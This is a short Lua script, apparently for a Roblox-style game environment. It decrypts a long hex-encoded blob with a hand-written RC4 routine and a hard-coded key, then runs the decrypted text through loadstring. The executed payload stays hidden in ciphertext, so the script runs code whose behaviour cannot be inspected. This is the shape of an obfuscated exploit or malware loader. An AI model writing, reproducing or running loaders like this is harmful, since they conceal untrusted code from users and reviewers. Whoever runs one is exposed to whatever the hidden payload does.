--[[ ⚓ El Capitan on top ]]
local k="b39e871d1b145776ec3c11b94560d71c4272cc2a8553eaa1d9efe555ca2f2dd1"
local d="576973e4fe91a37bc8be7513e288d9539c1067dab92651d402f9c38abb2721ea103f3939a4aa6af60949c052e026b5f9f200c3ee592850b128c70fab93cf6c7e8712d8ba50cb77fc46761f5ad78cd7896eef539f2d0bcf3ad8ae14e233a5dee5e48e50b08cb1870e0d8ed6f99ea413f6bb590690f600698daf5dae40bc4b8153068cbb5cb8c5e1aa218bc584f7fac573a5f16f9344d364d98eab6086b6dfe18aa0a6ee3a822d10dcd3b171b4ea78d9efb7bb6a1a73721acab9a6e18520ccfa3b542bc758a76540db2a7a12aa176aead61b23dc9308ad17d56f3449137849ce57ec38018efcbfc75519093ca5a3973a770702f90684e33f796bebc0fd095e80e4e607ba4de73013cae5cdae43ff4c26c3e928b417bba5f2fdb21edc7dcc36a7a98153848afe66d1f142040a2e92e72f0bc020831ca8e33be4a24578f1ad8512a750efc7a40a2b142003cf6eaacee0ea85cff19dd01f35fabb76678a657cfd079ea5a28282feeae345d4d55e5bb866223b559f871b052d820f0e15c999a4a136b3b9107b4729de685245e925ee6a37aaf2b78aef04aabf5888b0a42d022f2e0e6936c7c37984888af60d8316ad2f6f8aef2af3aac5ff5a32df549606dfb0c2f3c5e1cdcffa9a8b68d1bb7f250718dc83e2e33669b2775f3942fa62335a944fe4c933a0609f0e21bf025fbd57cd205558f481325ea430d11c619b707e8ca05ae221c1a76831d5ce63eea4db511a0f66b4ea0d57"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
